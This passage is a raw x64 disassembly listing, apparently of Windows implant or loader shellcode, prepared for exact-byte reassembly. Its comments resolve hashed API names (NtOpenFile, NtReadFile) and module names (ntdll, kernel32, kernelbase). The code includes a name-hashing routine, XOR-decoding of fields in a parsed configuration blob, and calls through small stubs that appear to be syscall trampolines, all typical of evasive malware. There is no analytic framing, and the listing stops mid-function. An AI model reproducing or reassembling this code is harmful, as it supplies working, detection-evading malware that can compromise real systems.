00002fee: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002ff0: 48 83 c0 01                add rax, 1
00002ff4: 45 38 c8                   cmp r8b, r9b
00002ff7: 75 1f                      jne 0x3018
00002ff9: 44 0f b6 04 01             movzx r8d, byte ptr [rcx + rax]
00002ffe: 44 0f b6 0c 02             movzx r9d, byte ptr [rdx + rax]
00003003: 45 84 c0                   test r8b, r8b
00003006: 75 e8                      jne 0x2ff0
00003008: 41 0f b6 c1                movzx eax, r9b
0000300c: f7 d8                      neg eax
0000300e: c3                         ret
0000300f: 90                         nop
00003010: 31 c0                      xor eax, eax
00003012: c3                         ret
00003013: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003018: 41 0f b6 c0                movzx eax, r8b
0000301c: 44 29 c8                   sub eax, r9d
0000301f: c3                         ret
00003020: 31 c0                      xor eax, eax
00003022: 48 85 c9                   test rcx, rcx
00003025: 74 19                      je 0x3040
00003027: 80 39 00                   cmp byte ptr [rcx], 0
0000302a: 74 1c                      je 0x3048
0000302c: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003030: 48 83 c0 01                add rax, 1
00003034: 80 3c 01 00                cmp byte ptr [rcx + rax], 0
00003038: 75 f6                      jne 0x3030
0000303a: c3                         ret
0000303b: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003040: c3                         ret
00003041: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003048: c3                         ret
00003049: 90                         nop
0000304a: 90                         nop
0000304b: 90                         nop
0000304c: 90                         nop
0000304d: 90                         nop
0000304e: 90                         nop
0000304f: 90                         nop
00003050: 48 85 c9                   test rcx, rcx
00003053: 74 4b                      je 0x30a0
00003055: 48 85 d2                   test rdx, rdx
00003058: 74 46                      je 0x30a0
0000305a: 44 0f b6 0a                movzx r9d, byte ptr [rdx]
0000305e: 48 89 c8                   mov rax, rcx
00003061: 45 84 c9                   test r9b, r9b
00003064: 75 0e                      jne 0x3074
00003066: eb 37                      jmp 0x309f
00003068: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003070: 48 83 c1 01                add rcx, 1
00003074: 0f b6 01                   movzx eax, byte ptr [rcx]
00003077: 84 c0                      test al, al
00003079: 74 25                      je 0x30a0
0000307b: 41 38 c1                   cmp r9b, al
0000307e: 75 f0                      jne 0x3070
00003080: 45 89 c8                   mov r8d, r9d
00003083: 31 c0                      xor eax, eax
00003085: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003088: 44 38 04 01                cmp byte ptr [rcx + rax], r8b
0000308c: 75 e2                      jne 0x3070
0000308e: 48 83 c0 01                add rax, 1
00003092: 44 0f b6 04 02             movzx r8d, byte ptr [rdx + rax]
00003097: 45 84 c0                   test r8b, r8b
0000309a: 75 ec                      jne 0x3088
0000309c: 48 89 c8                   mov rax, rcx
0000309f: c3                         ret
000030a0: 31 c0                      xor eax, eax
000030a2: c3                         ret
000030a3: 90                         nop
000030a4: 90                         nop
000030a5: 90                         nop
000030a6: 90                         nop
000030a7: 90                         nop
000030a8: 90                         nop
000030a9: 90                         nop
000030aa: 90                         nop
000030ab: 90                         nop
000030ac: 90                         nop
000030ad: 90                         nop
000030ae: 90                         nop
000030af: 90                         nop
000030b0: 48 85 c9                   test rcx, rcx
000030b3: 74 0b                      je 0x30c0
000030b5: e9 16 00 00 00             jmp 0x30d0   ; GAS-encoding override (exact bytes)
000030ba: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000030c0: 31 c0                      xor eax, eax
000030c2: c3                         ret
000030c3: 90                         nop
000030c4: 90                         nop
000030c5: 90                         nop
000030c6: 90                         nop
000030c7: 90                         nop
000030c8: 90                         nop
000030c9: 90                         nop
000030ca: 90                         nop
000030cb: 90                         nop
000030cc: 90                         nop
000030cd: 90                         nop
000030ce: 90                         nop
000030cf: 90                         nop
000030d0: 66 83 39 00                cmp word ptr [rcx], 0
000030d4: 74 49                      je 0x311f
000030d6: 31 c0                      xor eax, eax
000030d8: eb 29                      jmp 0x3103
000030da: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000030e0: 66 83 7c 41 04 00          cmp word ptr [rcx + rax*2 + 4], 0
000030e6: 4c 8d 40 02                lea r8, [rax + 2]
000030ea: 74 23                      je 0x310f
000030ec: 66 83 7c 41 06 00          cmp word ptr [rcx + rax*2 + 6], 0
000030f2: 4c 8d 40 03                lea r8, [rax + 3]
000030f6: 74 17                      je 0x310f
000030f8: 48 83 c0 04                add rax, 4
000030fc: 66 83 3c 41 00             cmp word ptr [rcx + rax*2], 0
00003101: 74 15                      je 0x3118
00003103: 66 83 7c 41 02 00          cmp word ptr [rcx + rax*2 + 2], 0
00003109: 4c 8d 40 01                lea r8, [rax + 1]
0000310d: 75 d1                      jne 0x30e0
0000310f: 4c 89 c0                   mov rax, r8
00003112: c3                         ret
00003113: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003118: 49 89 c0                   mov r8, rax
0000311b: 4c 89 c0                   mov rax, r8
0000311e: c3                         ret
0000311f: 45 31 c0                   xor r8d, r8d
00003122: eb eb                      jmp 0x310f
00003124: 90                         nop
00003125: 90                         nop
00003126: 90                         nop
00003127: 90                         nop
00003128: 90                         nop
00003129: 90                         nop
0000312a: 90                         nop
0000312b: 90                         nop
0000312c: 90                         nop
0000312d: 90                         nop
0000312e: 90                         nop
0000312f: 90                         nop
00003130: 55                         push rbp
00003131: ba b0 da 18 77             mov edx, 0x7718dab0   ; API hash 0x7718dab0 -> NtOpenFile
00003136: 48 89 e5                   mov rbp, rsp
00003139: 53                         push rbx
0000313a: 48 89 cb                   mov rbx, rcx
0000313d: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003141: 48 83 ec 40                sub rsp, 0x40
00003145: 4c 8b 01                   mov r8, qword ptr [rcx]
00003148: e8 73 de ff ff             call 0xfc0
0000314d: 41 b8 01 00 00 00          mov r8d, 1
00003153: 31 d2                      xor edx, edx
00003155: 48 89 83 90 01 00 00       mov qword ptr [rbx + 0x190], rax
0000315c: 48 89 c1                   mov rcx, rax
0000315f: e8 0c e7 ff ff             call 0x1870
00003164: 48 8b 8b 90 01 00 00       mov rcx, qword ptr [rbx + 0x190]
0000316b: 66 89 83 98 01 00 00       mov word ptr [rbx + 0x198], ax
00003172: e8 29 e3 ff ff             call 0x14a0
00003177: 4c 8b 03                   mov r8, qword ptr [rbx]
0000317a: ba cd 57 c5 ed             mov edx, 0xedc557cd   ; API hash 0xedc557cd -> NtReadFile
0000317f: 48 89 d9                   mov rcx, rbx
00003182: 48 89 83 a0 01 00 00       mov qword ptr [rbx + 0x1a0], rax
00003189: e8 32 de ff ff             call 0xfc0
0000318e: 41 b8 01 00 00 00          mov r8d, 1
00003194: 31 d2                      xor edx, edx
00003196: 48 89 83 a8 01 00 00       mov qword ptr [rbx + 0x1a8], rax
0000319d: 48 89 c1                   mov rcx, rax
000031a0: e8 cb e6 ff ff             call 0x1870
000031a5: 48 8b 8b a8 01 00 00       mov rcx, qword ptr [rbx + 0x1a8]
000031ac: 66 89 83 b0 01 00 00       mov word ptr [rbx + 0x1b0], ax
000031b3: e8 e8 e2 ff ff             call 0x14a0
000031b8: 41 b8 01 00 00 00          mov r8d, 1
000031be: ba 2f 7e f3 cf             mov edx, 0xcff37e2f   ; module-name hash 0xcff37e2f -> kernelbase.dll
000031c3: 31 c9                      xor ecx, ecx
000031c5: 48 89 83 b8 01 00 00       mov qword ptr [rbx + 0x1b8], rax
000031cc: 48 c7 44 24 30 00 00 00 00 mov qword ptr [rsp + 0x30], 0
000031d5: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
000031de: e8 9d df ff ff             call 0x1180
000031e3: 48 89 c1                   mov rcx, rax
000031e6: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
000031eb: e8 c0 fe ff ff             call 0x30b0
000031f0: 4c 8d 4c 24 30             lea r9, [rsp + 0x30]
000031f5: 45 31 c0                   xor r8d, r8d
000031f8: 31 d2                      xor edx, edx
000031fa: 01 c0                      add eax, eax
000031fc: b9 01 00 00 00             mov ecx, 1
00003201: 66 89 44 24 30             mov word ptr [rsp + 0x30], ax
00003206: 83 c0 02                   add eax, 2
00003209: 66 89 44 24 32             mov word ptr [rsp + 0x32], ax
0000320e: 48 8d 43 10                lea rax, [rbx + 0x10]
00003212: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00003217: ff 93 e0 00 00 00          call qword ptr [rbx + 0xe0]
0000321d: 41 b8 01 00 00 00          mov r8d, 1
00003223: ba ae 44 c9 56             mov edx, 0x56c944ae   ; module-name hash 0x56c944ae -> ntdll.dll
00003228: 31 c9                      xor ecx, ecx
0000322a: e8 51 df ff ff             call 0x1180
0000322f: 48 8b 13                   mov rdx, qword ptr [rbx]
00003232: 48 89 d9                   mov rcx, rbx
00003235: 49 89 c0                   mov r8, rax
00003238: e8 d3 e6 ff ff             call 0x1910
0000323d: 44 0f b7 8b 80 01 00 00    movzx r9d, word ptr [rbx + 0x180]
00003245: 66 45 85 c9                test r9w, r9w
00003249: 75 6d                      jne 0x32b8
0000324b: 45 31 c0                   xor r8d, r8d
0000324e: 31 d2                      xor edx, edx
00003250: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
00003257: ff 93 78 01 00 00          call qword ptr [rbx + 0x178]
0000325d: 41 b8 01 00 00 00          mov r8d, 1
00003263: ba 5a 3d 6e fe             mov edx, 0xfe6e3d5a   ; module-name hash 0xfe6e3d5a -> kernel32.dll
00003268: 31 c9                      xor ecx, ecx
0000326a: e8 11 df ff ff             call 0x1180
0000326f: 48 8b 53 08                mov rdx, qword ptr [rbx + 8]
00003273: 48 89 d9                   mov rcx, rbx
00003276: 49 89 c0                   mov r8, rax
00003279: e8 92 e6 ff ff             call 0x1910
0000327e: 48 8b 53 10                mov rdx, qword ptr [rbx + 0x10]
00003282: 4c 8b 44 24 38             mov r8, qword ptr [rsp + 0x38]
00003287: 48 89 d9                   mov rcx, rbx
0000328a: e8 81 e6 ff ff             call 0x1910
0000328f: 44 0f b7 8b 80 01 00 00    movzx r9d, word ptr [rbx + 0x180]
00003297: 66 45 85 c9                test r9w, r9w
0000329b: 75 43                      jne 0x32e0
0000329d: 45 31 c0                   xor r8d, r8d
000032a0: 31 d2                      xor edx, edx
000032a2: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
000032a9: ff 93 78 01 00 00          call qword ptr [rbx + 0x178]
000032af: 48 8b 5d f8                mov rbx, qword ptr [rbp - 8]
000032b3: c9                         leave
000032b4: c3                         ret
000032b5: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000032b8: 48 8b 83 88 01 00 00       mov rax, qword ptr [rbx + 0x188]
000032bf: 45 31 c0                   xor r8d, r8d
000032c2: 31 d2                      xor edx, edx
000032c4: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
000032cb: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
000032d0: e8 6c cd ff ff             call 0x41
000032d5: eb 86                      jmp 0x325d
000032d7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000032e0: 48 8b 83 88 01 00 00       mov rax, qword ptr [rbx + 0x188]
000032e7: 45 31 c0                   xor r8d, r8d
000032ea: 31 d2                      xor edx, edx
000032ec: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
000032f3: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
000032f8: e8 44 cd ff ff             call 0x41
000032fd: 48 8b 5d f8                mov rbx, qword ptr [rbp - 8]
00003301: c9                         leave
00003302: c3                         ret
00003303: 90                         nop
00003304: 90                         nop
00003305: 90                         nop
00003306: 90                         nop
00003307: 90                         nop
00003308: 90                         nop
00003309: 90                         nop
0000330a: 90                         nop
0000330b: 90                         nop
0000330c: 90                         nop
0000330d: 90                         nop
0000330e: 90                         nop
0000330f: 90                         nop
00003310: 41 54                      push r12
00003312: 56                         push rsi
00003313: 48 89 ce                   mov rsi, rcx
00003316: 31 c9                      xor ecx, ecx
00003318: 53                         push rbx
00003319: 48 89 d3                   mov rbx, rdx
0000331c: ba 44 00 00 00             mov edx, 0x44
00003321: 48 83 ec 20                sub rsp, 0x20
00003325: e8 26 ea ff ff             call 0x1d50
0000332a: 8b 53 0c                   mov edx, dword ptr [rbx + 0xc]
0000332d: 49 89 c4                   mov r12, rax
00003330: 48 8b 03                   mov rax, qword ptr [rbx]
00003333: 49 89 04 24                mov qword ptr [r12], rax
00003337: 8b 43 08                   mov eax, dword ptr [rbx + 8]
0000333a: 41 89 54 24 0c             mov dword ptr [r12 + 0xc], edx
0000333f: 41 89 44 24 08             mov dword ptr [r12 + 8], eax
00003344: 85 d2                      test edx, edx
00003346: 0f 85 84 01 00 00          jne 0x34d0
0000334c: ba 11 00 00 00             mov edx, 0x11
00003351: 48 01 d3                   add rbx, rdx
00003354: 8b 03                      mov eax, dword ptr [rbx]
00003356: 8b 53 08                   mov edx, dword ptr [rbx + 8]
00003359: 41 89 44 24 18             mov dword ptr [r12 + 0x18], eax
0000335e: 8b 43 04                   mov eax, dword ptr [rbx + 4]
00003361: 41 89 54 24 20             mov dword ptr [r12 + 0x20], edx
00003366: 41 89 44 24 1c             mov dword ptr [r12 + 0x1c], eax
0000336b: 85 d2                      test edx, edx
0000336d: 75 61                      jne 0x33d0
0000336f: b9 0d 00 00 00             mov ecx, 0xd
00003374: 48 01 cb                   add rbx, rcx
00003377: 8b 13                      mov edx, dword ptr [rbx]
00003379: 41 89 54 24 2c             mov dword ptr [r12 + 0x2c], edx
0000337e: 85 d2                      test edx, edx
00003380: 75 77                      jne 0x33f9
00003382: b9 05 00 00 00             mov ecx, 5
00003387: 48 01 cb                   add rbx, rcx
0000338a: 8b 13                      mov edx, dword ptr [rbx]
0000338c: 41 89 54 24 38             mov dword ptr [r12 + 0x38], edx
00003391: 85 d2                      test edx, edx
00003393: 0f 85 c9 00 00 00          jne 0x3462
00003399: 0f b6 53 05                movzx edx, byte ptr [rbx + 5]
0000339d: 89 96 08 03 00 00          mov dword ptr [rsi + 0x308], edx
000033a3: 85 d2                      test edx, edx
000033a5: 74 15                      je 0x33bc
000033a7: b8 06 00 00 00             mov eax, 6
000033ac: 48 8d 0c 03                lea rcx, [rbx + rax]
000033b0: e8 9b e9 ff ff             call 0x1d50
000033b5: 48 89 86 10 03 00 00       mov qword ptr [rsi + 0x310], rax
000033bc: 48 83 c4 20                add rsp, 0x20
000033c0: 4c 89 e0                   mov rax, r12
000033c3: 5b                         pop rbx
000033c4: 5e                         pop rsi
000033c5: 41 5c                      pop r12
000033c7: c3                         ret
000033c8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000033d0: 48 8d 4b 0c                lea rcx, [rbx + 0xc]
000033d4: e8 77 e9 ff ff             call 0x1d50
000033d9: 41 8b 4c 24 20             mov ecx, dword ptr [r12 + 0x20]
000033de: 49 89 44 24 24             mov qword ptr [r12 + 0x24], rax
000033e3: 85 c9                      test ecx, ecx
000033e5: 74 88                      je 0x336f
000033e7: 48 83 c1 0c                add rcx, 0xc
000033eb: 48 01 cb                   add rbx, rcx
000033ee: 8b 13                      mov edx, dword ptr [rbx]
000033f0: 41 89 54 24 2c             mov dword ptr [r12 + 0x2c], edx
000033f5: 85 d2                      test edx, edx
000033f7: 74 89                      je 0x3382
000033f9: 48 8d 4b 04                lea rcx, [rbx + 4]
000033fd: e8 4e e9 ff ff             call 0x1d50
00003402: 49 89 44 24 30             mov qword ptr [r12 + 0x30], rax
00003407: 48 89 c2                   mov rdx, rax
0000340a: 41 8b 44 24 2c             mov eax, dword ptr [r12 + 0x2c]
0000340f: 85 c0                      test eax, eax
00003411: 74 1a                      je 0x342d
00003413: 31 c9                      xor ecx, ecx
00003415: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003418: 30 04 0a                   xor byte ptr [rdx + rcx], al
0000341b: 41 8b 44 24 2c             mov eax, dword ptr [r12 + 0x2c]
00003420: 48 83 c1 01                add rcx, 1
00003424: 49 8b 54 24 30             mov rdx, qword ptr [r12 + 0x30]
00003429: 39 c8                      cmp eax, ecx
0000342b: 77 eb                      ja 0x3418
0000342d: 48 89 f1                   mov rcx, rsi
00003430: 45 31 c0                   xor r8d, r8d
00003433: e8 18 da ff ff             call 0xe50
00003438: 41 8b 4c 24 2c             mov ecx, dword ptr [r12 + 0x2c]
0000343d: 48 89 86 10 02 00 00       mov qword ptr [rsi + 0x210], rax
00003444: 85 c9                      test ecx, ecx
00003446: 0f 84 36 ff ff ff          je 0x3382
0000344c: 48 83 c1 04                add rcx, 4
00003450: 48 01 cb                   add rbx, rcx
00003453: 8b 13                      mov edx, dword ptr [rbx]
00003455: 41 89 54 24 38             mov dword ptr [r12 + 0x38], edx
0000345a: 85 d2                      test edx, edx
0000345c: 0f 84 37 ff ff ff          je 0x3399
00003462: 48 8d 4b 04                lea rcx, [rbx + 4]
00003466: e8 e5 e8 ff ff             call 0x1d50
0000346b: 49 89 44 24 3c             mov qword ptr [r12 + 0x3c], rax
00003470: 48 89 c2                   mov rdx, rax
00003473: 41 8b 44 24 38             mov eax, dword ptr [r12 + 0x38]
00003478: 85 c0                      test eax, eax
0000347a: 74 19                      je 0x3495
0000347c: 31 c9                      xor ecx, ecx
0000347e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00003480: 30 04 0a                   xor byte ptr [rdx + rcx], al
00003483: 41 8b 44 24 38             mov eax, dword ptr [r12 + 0x38]
00003488: 48 83 c1 01                add rcx, 1
0000348c: 49 8b 54 24 3c             mov rdx, qword ptr [r12 + 0x3c]
00003491: 39 c8                      cmp eax, ecx
00003493: 77 eb                      ja 0x3480
00003495: 48 89 f1                   mov rcx, rsi
00003498: e8 33 d7 ff ff             call 0xbd0
0000349d: 41 8b 44 24 38             mov eax, dword ptr [r12 + 0x38]
000034a2: 85 c0                      test eax, eax
000034a4: 0f 84 ef fe ff ff          je 0x3399
000034aa: 0f b6 54 03 04             movzx edx, byte ptr [rbx + rax + 4]
000034af: 48 83 c0 05                add rax, 5
000034b3: 89 96 08 03 00 00          mov dword ptr [rsi + 0x308], edx
000034b9: 85 d2                      test edx, edx
000034bb: 0f 85 eb fe ff ff          jne 0x33ac
000034c1: 48 83 c4 20                add rsp, 0x20
000034c5: 4c 89 e0                   mov rax, r12
000034c8: 5b                         pop rbx
000034c9: 5e                         pop rsi
000034ca: 41 5c                      pop r12
000034cc: c3                         ret
000034cd: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000034d0: 48 8d 4b 10                lea rcx, [rbx + 0x10]
000034d4: e8 77 e8 ff ff             call 0x1d50
000034d9: 41 8b 54 24 0c             mov edx, dword ptr [r12 + 0xc]
000034de: 49 89 44 24 10             mov qword ptr [r12 + 0x10], rax
000034e3: 85 d2                      test edx, edx
000034e5: 0f 84 61 fe ff ff          je 0x334c
000034eb: 48 83 c2 10                add rdx, 0x10
000034ef: e9 5d fe ff ff             jmp 0x3351
000034f4: 90                         nop
000034f5: 90                         nop
000034f6: 90                         nop
000034f7: 90                         nop
000034f8: 90                         nop
000034f9: 90                         nop
000034fa: 90                         nop
000034fb: 90                         nop
000034fc: 90                         nop
000034fd: 90                         nop
000034fe: 90                         nop
000034ff: 90                         nop
00003500: 41 89 c8                   mov r8d, ecx
00003503: 0f be ca                   movsx ecx, dl
00003506: 44 01 c1                   add ecx, r8d
00003509: 89 c8                      mov eax, ecx
0000350b: c1 e8 08                   shr eax, 8
0000350e: 01 c8                      add eax, ecx
00003510: 89 c1                      mov ecx, eax
00003512: c1 e1 07                   shl ecx, 7
00003515: 31 c8                      xor eax, ecx
00003517: c3                         ret
00003518: 90                         nop
00003519: 90                         nop
0000351a: 90                         nop
0000351b: 90                         nop
0000351c: 90                         nop
0000351d: 90                         nop
0000351e: 90                         nop
0000351f: 90                         nop
00003520: 41 89 c8                   mov r8d, ecx
00003523: 0f b6 ca                   movzx ecx, dl
00003526: 44 01 c1                   add ecx, r8d
00003529: 89 c8                      mov eax, ecx
0000352b: c1 e8 08                   shr eax, 8
0000352e: 01 c8                      add eax, ecx
00003530: 89 c1                      mov ecx, eax
00003532: c1 e1 07                   shl ecx, 7
00003535: 31 c8                      xor eax, ecx
00003537: c3                         ret
00003538: 90                         nop
00003539: 90                         nop
0000353a: 90                         nop
0000353b: 90                         nop
0000353c: 90                         nop
0000353d: 90                         nop
0000353e: 90                         nop
0000353f: 90                         nop
00003540: 55                         push rbp
00003541: 48 89 e5                   mov rbp, rsp
00003544: 41 55                      push r13
00003546: 4d 89 c5                   mov r13, r8
00003549: 41 54                      push r12
0000354b: 49 89 d4                   mov r12, rdx
0000354e: 53                         push rbx
0000354f: 48 89 cb                   mov rbx, rcx
00003552: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003556: 48 81 ec a0 00 00 00       sub rsp, 0xa0
0000355d: 48 8b 81 30 01 00 00       mov rax, qword ptr [rcx + 0x130]
00003564: 48 89 54 24 40             mov qword ptr [rsp + 0x40], rdx
00003569: 48 8d 54 24 30             lea rdx, [rsp + 0x30]
0000356e: 4c 89 44 24 48             mov qword ptr [rsp + 0x48], r8
00003573: 4c 8d 44 24 2c             lea r8, [rsp + 0x2c]
00003578: c7 44 24 2c 00 00 00 00    mov dword ptr [rsp + 0x2c], 0
00003580: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
00003585: 48 c7 44 24 38 02 00 00 00 mov qword ptr [rsp + 0x38], 2
0000358e: e8 2d e9 ff ff             call 0x1ec0
00003593: 8b 54 24 2c                mov edx, dword ptr [rsp + 0x2c]
00003597: 85 d2                      test edx, edx
00003599: 75 1a                      jne 0x35b5
0000359b: 44 0f b7 83 38 01 00 00    movzx r8d, word ptr [rbx + 0x138]
000035a3: 66 45 85 c0                test r8w, r8w
000035a7: 75 17                      jne 0x35c0
000035a9: 4c 89 ea                   mov rdx, r13
000035ac: 4c 89 e1                   mov rcx, r12
000035af: ff 93 30 01 00 00          call qword ptr [rbx + 0x130]
000035b5: 48 8d 65 e8                lea rsp, [rbp - 0x18]
000035b9: 5b                         pop rbx
000035ba: 41 5c                      pop r12
000035bc: 41 5d                      pop r13
000035be: 5d                         pop rbp
000035bf: c3                         ret
000035c0: 4c 8b 8b 40 01 00 00       mov r9, qword ptr [rbx + 0x140]
000035c7: 4c 89 ea                   mov rdx, r13
000035ca: 4c 89 e1                   mov rcx, r12
000035cd: e8 7b ca ff ff             call 0x4d
000035d2: 48 8d 65 e8                lea rsp, [rbp - 0x18]
000035d6: 5b                         pop rbx
000035d7: 41 5c                      pop r12
000035d9: 41 5d                      pop r13
000035db: 5d                         pop rbp
000035dc: c3                         ret
000035dd: 90                         nop
000035de: 90                         nop
000035df: 90                         nop
000035e0: 55                         push rbp
000035e1: 48 89 e5                   mov rbp, rsp
000035e4: 41 55                      push r13
000035e6: 4d 89 c5                   mov r13, r8
000035e9: 41 54                      push r12
000035eb: 49 89 d4                   mov r12, rdx
000035ee: 57                         push rdi
000035ef: 56                         push rsi
000035f0: 4c 89 ce                   mov rsi, r9
000035f3: 53                         push rbx
000035f4: 48 89 cb                   mov rbx, rcx
000035f7: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000035fb: 48 81 ec c0 00 00 00       sub rsp, 0xc0
00003602: 48 8b 81 60 01 00 00       mov rax, qword ptr [rcx + 0x160]
00003609: 48 8b 7d 30                mov rdi, qword ptr [rbp + 0x30]
0000360d: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00003612: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00003617: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
0000361c: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
0000361f: 4c 89 44 24 68             mov qword ptr [rsp + 0x68], r8
00003624: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003629: 48 89 84 24 80 00 00 00    mov qword ptr [rsp + 0x80], rax
00003631: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003634: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
0000363c: 48 c7 44 24 58 06 00 00 00 mov qword ptr [rsp + 0x58], 6
00003645: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
0000364a: 48 89 7c 24 78             mov qword ptr [rsp + 0x78], rdi
0000364f: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00003657: e8 64 e8 ff ff             call 0x1ec0
0000365c: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003660: 85 d2                      test edx, edx
00003662: 75 2c                      jne 0x3690
00003664: 0f b7 83 68 01 00 00       movzx eax, word ptr [rbx + 0x168]
0000366b: 66 85 c0                   test ax, ax
0000366e: 75 30                      jne 0x36a0
00003670: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003673: 49 89 f9                   mov r9, rdi
00003676: 49 89 f0                   mov r8, rsi
00003679: 4c 89 ea                   mov rdx, r13
0000367c: 4c 89 e1                   mov rcx, r12
0000367f: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003683: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003686: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
0000368a: ff 93 60 01 00 00          call qword ptr [rbx + 0x160]
00003690: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003694: 5b                         pop rbx
00003695: 5e                         pop rsi
00003696: 5f                         pop rdi
00003697: 41 5c                      pop r12
00003699: 41 5d                      pop r13
0000369b: 5d                         pop rbp
0000369c: c3                         ret
0000369d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000036a0: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
000036a4: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
000036a7: 49 89 f9                   mov r9, rdi
000036aa: 49 89 f0                   mov r8, rsi
000036ad: 48 8b 93 70 01 00 00       mov rdx, qword ptr [rbx + 0x170]
000036b4: 4c 89 e1                   mov rcx, r12
000036b7: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
000036bb: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
000036be: 48 89 54 24 38             mov qword ptr [rsp + 0x38], rdx
000036c3: 4c 89 ea                   mov rdx, r13
000036c6: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
000036ca: e8 70 c9 ff ff             call 0x3f
000036cf: 48 8d 65 d8                lea rsp, [rbp - 0x28]
000036d3: 5b                         pop rbx
000036d4: 5e                         pop rsi
000036d5: 5f                         pop rdi
000036d6: 41 5c                      pop r12
000036d8: 41 5d                      pop r13
000036da: 5d                         pop rbp
000036db: c3                         ret
000036dc: 90                         nop
000036dd: 90                         nop
000036de: 90                         nop
000036df: 90                         nop
000036e0: 55                         push rbp
000036e1: 31 c0                      xor eax, eax
000036e3: 48 89 e5                   mov rbp, rsp
000036e6: 41 57                      push r15
000036e8: 41 56                      push r14
000036ea: 49 89 d6                   mov r14, rdx
000036ed: 41 55                      push r13
000036ef: 41 54                      push r12
000036f1: 45 89 c4                   mov r12d, r8d
000036f4: 57                         push rdi
000036f5: 56                         push rsi
000036f6: 4c 89 ce                   mov rsi, r9
000036f9: 53                         push rbx
000036fa: 48 89 cb                   mov rbx, rcx
000036fd: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003701: 48 81 ec f0 00 00 00       sub rsp, 0xf0
00003708: 48 8b 51 78                mov rdx, qword ptr [rcx + 0x78]
0000370c: 83 7d 48 01                cmp dword ptr [rbp + 0x48], 1
00003710: 48 8b 7d 38                mov rdi, qword ptr [rbp + 0x38]
00003714: 4c 8b 6d 40                mov r13, qword ptr [rbp + 0x40]
00003718: 0f 94 c0                   sete al
0000371b: 4c 8d 44 24 7c             lea r8, [rsp + 0x7c]
00003720: 4c 8b 7d 58                mov r15, qword ptr [rbp + 0x58]
00003724: 48 89 94 24 80 00 00 00    mov qword ptr [rsp + 0x80], rdx
0000372c: 48 c1 e0 02                shl rax, 2
00003730: 48 8d 94 24 80 00 00 00    lea rdx, [rsp + 0x80]
00003738: c7 44 24 7c 00 00 00 00    mov dword ptr [rsp + 0x7c], 0
00003740: 48 c7 84 24 88 00 00 00 06 00 00 00 mov qword ptr [rsp + 0x88], 6
0000374c: 48 c7 84 24 90 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x90], 0
00003758: 4c 89 bc 24 98 00 00 00    mov qword ptr [rsp + 0x98], r15
00003760: 48 89 bc 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rdi
00003768: 4c 89 ac 24 a8 00 00 00    mov qword ptr [rsp + 0xa8], r13
00003770: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00003778: 48 c7 84 24 b8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xb8], 0
00003784: e8 37 e7 ff ff             call 0x1ec0
00003789: 8b 54 24 7c                mov edx, dword ptr [rsp + 0x7c]
0000378d: 49 89 06                   mov qword ptr [r14], rax
00003790: 85 d2                      test edx, edx
00003792: 74 1c                      je 0x37b0
00003794: 48 85 c0                   test rax, rax
00003797: 0f 94 c0                   sete al
0000379a: 0f b6 c0                   movzx eax, al
0000379d: 48 8d 65 c8                lea rsp, [rbp - 0x38]
000037a1: 5b                         pop rbx
